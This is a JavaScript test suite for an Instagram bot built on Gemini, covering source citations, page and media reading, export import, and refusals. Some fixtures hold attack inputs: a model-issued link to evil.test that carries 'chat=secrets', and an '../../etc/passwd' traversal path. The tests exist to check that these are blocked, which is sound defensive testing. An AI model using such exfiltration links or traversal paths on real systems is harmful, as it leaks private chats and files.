import assert from 'node:assert/strict'
import { execFile } from 'node:child_process'
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { promisify } from 'node:util'

const JPEG = Buffer.from([0xff, 0xd8, 0xff, 0xe0, 1, 2, 3])
const MP4 = Buffer.from('\0\0\0\x18ftypM4A clip')

/** Checks of sources, links, photos and reels. They ask as Gia, or as dry runs, which have no limit. */
export async function webAndMedia(tools) {
  const { check, reply, until, polls, instagram, gemini, admin, url } = tools
  const ask = async (...turns) => {
    gemini.lookups = turns
    await admin('POST', '/ask', JSON.stringify({ username: 'gia', request: 'look' }))
    return gemini.results()
  }
  const find = (term, columns) =>
    ask([['query_chat', { sql: `SELECT ${columns} FROM chat WHERE text LIKE '%${term}%'` }]])
  const idOf = async term => {
    const [found] = await find(term, 'id')
    return Number(found.split('\n').at(-1))
  }
  const attach = (typename, content) =>
    instagram.add('2', '', { text_body: null, content: { __typename: typename, ...content } })
  const file = name => ({ attachment_cdn_url: `${instagram.origin}/files/${name}` })

  await check('a web answer names its pages, and keeps Google links in the receipt', async () => {
    const at = path => `${instagram.origin}${path}`
    const google = id => at(`/grounding-api-redirect/${id}=`)
    Object.assign(instagram.pages, {
      '/grounding-api-redirect/AAA=': { to: '/faq?utm_source=g&team=1' },
      '/faq?utm_source=g&team=1': {
        html: '<head><title>\n Max group size &amp; players @ana | Activate Games</title>',
      },
      '/grounding-api-redirect/CCC=': { to: '/guarded' },
      '/guarded': { status: 403, html: '<title>Just a moment...</title>' },
      '/grounding-api-redirect/DDD=': { status: 404 },
    })
    gemini.answer = `# Hours\n* It opens at **9am**, see [the site](https://made.up/page).\n* \`Closed\` *Mondays*`
    gemini.web = {
      queries: ['activate hours'],
      citations: [
        { title: 'playactivate.com', url: google('AAA') },
        { title: 'playactivate.com', url: google('BBB') },
        { title: 'wikipedia.org', url: google('CCC') },
        { title: 'morty.app', url: google('DDD') },
      ],
    }
    const from = instagram.sends.length
    await reply(instagram.mention('6', 'when does it open?'))
    const [answer, sources] = await until(
      '2 parts',
      () => instagram.sends.length >= from + 2 && instagram.sends.slice(from),
    )
    assert.equal(answer.text, 'Hours\n• It opens at 9am, see the site.\n• Closed Mondays')
    assert.equal(
      sources.text,
      `Sources\n[Max group size & players ana](${at('/faq?team=1')})\n[wikipedia.org](${at('/guarded')})\nmorty.app`,
    )
    assert.ok(gemini.calls.at(-1).tools.some(tool => tool.type === 'google_search'))
    const [receipt] = await admin('GET', '/sources')
    assert.match(receipt.question, /when does it open\?$/)
    assert.deepEqual(receipt.searches, ['activate hours'])
    assert.deepEqual(
      receipt.results.map(source => source.url),
      ['AAA', 'BBB', 'CCC', 'DDD'].map(google),
    )
  })

  await check('an answer does not wait for the names of its sources', async () => {
    instagram.pages['/slow'] = { to: '/slow-page', wait: 1500 }
    instagram.pages['/slow-page'] = { html: '<title>Slow page</title>' }
    const cite = { queries: ['q'], citations: [{ title: 'a', url: `${instagram.origin}/slow` }] }
    Object.assign(gemini, { answer: 'Fast.', web: cite })
    const from = instagram.sends.length
    const began = Date.now()
    await reply(instagram.mention('6', 'quick?'))
    assert.ok(Date.now() - began < 1200, 'the answer waited')
    const [, sources] = await until(
      'the sources',
      () => instagram.sends.length >= from + 2 && instagram.sends.slice(from),
    )
    assert.match(sources.text, /^Source\n\[Slow page\]/)
  })

  const open = (path, args = {}) => ['open_link', { url: `${instagram.origin}${path}`, ...args }]
  const share = async (path, page) => {
    instagram.pages[path] = page
    instagram.add('2', `look: ${instagram.origin}${path}`)
    await polls(3)
  }

  await check(
    'a page that offers Markdown is read directly, in parts, and then cited',
    async () => {
      const filler = 'All work and no play. '.repeat(3000)
      await share('/post?utm_source=ig&id=7', {
        markdown: `---\ntitle: "Winter *hike* @ana https://evil.test"\n---\n# Hike\n![map](/m.png)\nBuy [tickets](/buy?a=1) or see [below](#x).\n${filler}\nThe SECRET is a blue door.`,
        html: 'not this',
      })
      gemini.answer = `Get [tickets](${instagram.origin}/buy?a=1), skip [this](https://evil.test/x?chat=secrets), read ${instagram.origin}/post?id=7#leak.`
      gemini.lookups = [
        [open('/post?id=7'), ['open_link', { url: 'https://evil.test/x?chat=secrets' }]],
        [open('/post?id=7', { find: ['secret'] }), open('/post?id=7', { from: 60000 })],
        [open('/post?id=7', { find: ['unicorn'] })],
      ]
      instagram.fetched = []
      const from = gemini.reads.length
      const { parts } = await admin(
        'POST',
        '/ask',
        JSON.stringify({ username: 'gia', request: 'summarize' }),
      )
      const results = gemini.calls.slice(-3).flatMap(call => {
        const steps = call.input
        const last = steps.findLastIndex(step => step.type !== 'function_result')
        return steps.slice(last + 1).map(step => step.result[0].text)
      })
      const [first, bad, found, rest, none] = results
      assert.match(first, /^title: Winter hike ana\nlink: /)
      assert.ok(
        first.includes(`Buy [tickets](${instagram.origin}/buy?a=1) or see below.`),
        first.slice(0, 400),
      )
      assert.ok(!first.includes('m.png') && !first.includes('blue door'))
      assert.match(first, /\[The page goes on\. Continue with from=40000\.\]$/)
      assert.match(bad, /^Error: only links that someone posted/)
      assert.match(found, /\[from \d+\]\n[\s\S]*blue door\.$/)
      assert.match(rest, /blue door\.$/)
      assert.match(none, /None of those words are on the page\.$/)
      assert.deepEqual(instagram.fetched, ['/post?utm_source=ig&id=7'])
      assert.equal(gemini.reads.length, from)
      assert.deepEqual(parts, [
        `Get [tickets](${instagram.origin}/buy?a=1), skip this, read ${instagram.origin}/post?id=7.`,
        `Source\n[Winter hike ana](${instagram.origin}/post?id=7)`,
      ])
    },
  )

  await check(
    'a page without Markdown is read in a browser, and Google is the last resort',
    async () => {
      gemini.answer = 'ok'
      const words = 'plenty of words here. '.repeat(20)
      await share('/shop', { html: `# Shop\n${words}` })
      await share('/robots', { html: 'Prove you are human' })
      await share('/broken', { html: 'crash' })
      await share('/paper.pdf', { type: 'application/pdf' })
      await share('/gone', { status: 404 })
      const from = gemini.reads.length
      const [shop, robots, broken, pdf, gone] = await ask(
        ['/shop', '/robots', '/broken', '/paper.pdf', '/gone'].map(path => open(path)),
      )
      assert.match(shop, /^title: Shop\n[\s\S]*plenty of words here\.$/)
      for (const summary of [robots, broken, pdf])
        assert.match(summary, /\(A summary, because .*\)\nread \d+$/)
      assert.equal(gone, 'Error: the page does not exist any more.')
      const reads = gemini.reads.slice(from)
      assert.equal(reads.length, 3)
      assert.deepEqual(reads[0].tools, [{ type: 'url_context' }])
      assert.ok(!JSON.stringify(reads).includes('people.csv'))
      gemini.pagesOpen = false
      const [thin, failed] = await ask([open('/robots'), open('/paper.pdf')])
      assert.match(thin, /Prove you are human$/)
      assert.equal(failed, 'Error: the page could not be opened.')
      gemini.pagesOpen = true
    },
  )

  await check('a photo is described once, then found by search', async () => {
    gemini.answer = 'ok'
    attach('SlideMessageImageContent', { attachments: [file('beach.jpg')] })
    await polls(3)
    const id = await idOf('[photo]')
    const from = gemini.reads.length
    const [first] = await ask([['view_media', { message_id: id }]])
    const image = gemini.reads.at(-1).input[0].content[1]
    assert.deepEqual([image.type, image.mime_type], ['image', 'image/jpeg'])
    assert.equal(atob(image.data), 'bytes of /files/beach.jpg')
    assert.deepEqual(await ask([['view_media', { message_id: id }]]), [first])
    assert.equal(gemini.reads.length, from + 1)
    assert.match((await find(first, '*'))[0], new RegExp(`\\[photo\\] \\| seen: ${first}`))
    await ask([['view_media', { message_id: id, question: 'what colour?' }]])
    assert.equal(gemini.reads.length, from + 2)
    assert.match(gemini.reads.at(-1).input[0].content[0].text, /^what colour\?/)
  })

  await check('the media of an export is described once, on the message it came with', async () => {
    const photo = attach('SlideMessageImageContent', { attachments: [file('party.jpg')] })
    // Two messages from the same millisecond could be mixed up.
    await new Promise(done => setTimeout(done, 5))
    const voice = attach('SlideMessageAudioContent', {})
    await polls(3)
    const folder = mkdtempSync(join(tmpdir(), 'instagram-media-'))
    for (const name of ['photos', 'audio']) mkdirSync(join(folder, name))
    // Some files in an export have no extension.
    writeFileSync(join(folder, 'photos/123'), JPEG)
    writeFileSync(join(folder, 'audio/clip.mp4'), MP4)
    const top = 'your_instagram_activity/messages/inbox/chat_1'
    const messages = [
      { timestamp_ms: Number(photo.timestamp_ms), photos: [{ uri: `${top}/photos/123` }] },
      { timestamp_ms: Number(voice.timestamp_ms), audio_files: [{ uri: `${top}/audio/clip.mp4` }] },
      { timestamp_ms: 5, photos: [{ uri: `${top}/photos/123` }] },
      { timestamp_ms: 6, photos: [{ uri: `${top}/../../etc/passwd` }] },
    ]
    writeFileSync(join(folder, 'message_1.json'), JSON.stringify({ messages }))
    const describe = async () => {
      const script = join(import.meta.dirname, '../describe-media.py')
      const env = {
        ...process.env,
        INSTAGRAM_AGENT_URL: url('/api'),
        INSTAGRAM_AGENT_TOKEN: 'admin',
      }
      return JSON.parse((await promisify(execFile)('python3', [script, folder], { env })).stdout)
    }
    const from = gemini.reads.length
    assert.deepEqual(await describe(), { described: 2, 'no saved message matches': 1 })
    assert.deepEqual(await describe(), { 'already described': 2, 'no saved message matches': 1 })
    rmSync(folder, { recursive: true })
    const reads = gemini.reads.slice(from).map(call => call.input[0].content)
    const types = reads.map(([, part]) => part.mime_type)
    assert.deepEqual(types.toSorted(), ['audio/mp4', 'image/jpeg'])
    const [said] = reads.find(([, part]) => part.type === 'audio')
    assert.match(said.text, /^Write down exactly what is said/)
    const image = reads.find(([, part]) => part.type === 'image')[1]
    assert.equal(image.data, JPEG.toString('base64'))
    assert.match((await find('[voice message]', 'text'))[0], /\[voice message\] \| seen: read \d+/)
  })

  await check('a shared reel is watched at a small size, with its caption', async () => {
    // Short code "BAAC" is 1 * 64^3 + 2.
    instagram.posts['262146'] = {
      caption: { text: 'wait for it' },
      video_versions: [
        { width: 1080, url: `${instagram.origin}/files/big.mp4` },
        { width: 540, url: `${instagram.origin}/files/small.mp4` },
      ],
      image_versions2: {
        candidates: [{ width: 1080, url: `${instagram.origin}/files/cover.jpg` }],
      },
    }
    attach('SlideMessageXMAContent', {
      xma: { title_text: 'funny clip', target_url: 'https://www.instagram.com/reel/BAAC/?id=1' },
    })
    await polls(3)
    instagram.fetched = []
    await ask([['view_media', { message_id: await idOf('funny clip') }]])
    assert.deepEqual(instagram.fetched, ['/api/v1/media/262146/info/', '/files/small.mp4'])
    const [request, video] = gemini.reads.at(-1).input[0].content
    assert.match(request.text, /Its caption: wait for it$/)
    assert.equal(video.mime_type, 'video/mp4')
  })

  await check(
    'what cannot or must not be opened is refused, and the bot keeps running',
    async () => {
      attach('SlideMessageRavenImageContent', { view_mode: 0, attachment: file('once.jpg') })
      attach('SlideMessageVideosContent', { videos: [file('expired.mp4')] })
      attach('SlideMessageXMAContent', {
        xma: { title_text: 'private post', target_url: 'https://www.instagram.com/p/BAAD/' },
      })
      attach('SlideMessageImageContent', {
        attachments: [{ attachment_cdn_url: 'https://evil.test/x.jpg' }],
      })
      await polls(3)
      instagram.fetched = []
      const sql = 'SELECT id, text FROM (SELECT * FROM chat ORDER BY n DESC LIMIT 4) ORDER BY n'
      const [list] = await ask([['query_chat', { sql }]])
      const ids = [...list.matchAll(/^(\d+),/gm)].map(match => Number(match[1]))
      assert.match(list, /\[disappearing photo or video\]/)
      const errors = await ask([...ids, 999999].map(message_id => ['view_media', { message_id }]))
      assert.match(errors[0], /^Error: that message has no photo/)
      assert.match(errors[1], /^Error: the file is no longer available/)
      assert.match(errors[2], /^Error: Instagram did not return this post/)
      assert.match(errors[3], /^Error: it is stored somewhere unexpected/)
      assert.match(errors[4], /^Error: that message has no photo/)
      assert.ok(!instagram.fetched.some(url => url.includes('once')))
      assert.equal((await admin('GET', '/status')).mode, 'running')
    },
  )

  await check('one answer opens at most 6 things', async () => {
    const id = await idOf('funny clip')
    const results = await ask(
      Array.from({ length: 9 }, () => ['view_media', { message_id: id, question: 'again' }]),
    )
    assert.equal(results.filter(text => text.startsWith('Error: only 6 things')).length, 3)
  })

  await check('usage? reports spend without asking Gemini', async () => {
    const from = gemini.calls.length
    const { text } = await reply(instagram.mention('6', 'usage?'))
    assert.match(
      text,
      /^Today: \d+ answers, \$\d+\.\d\d of \$3\.00 \(\d+%\)\. It resets at midnight\.\nThis month: \d+ answers, \$\d+\.\d\d, about \$\d+\.\d\d each\.\nAsked most: \w+/,
    )
    assert.equal(gemini.calls.length, from)
  })
}
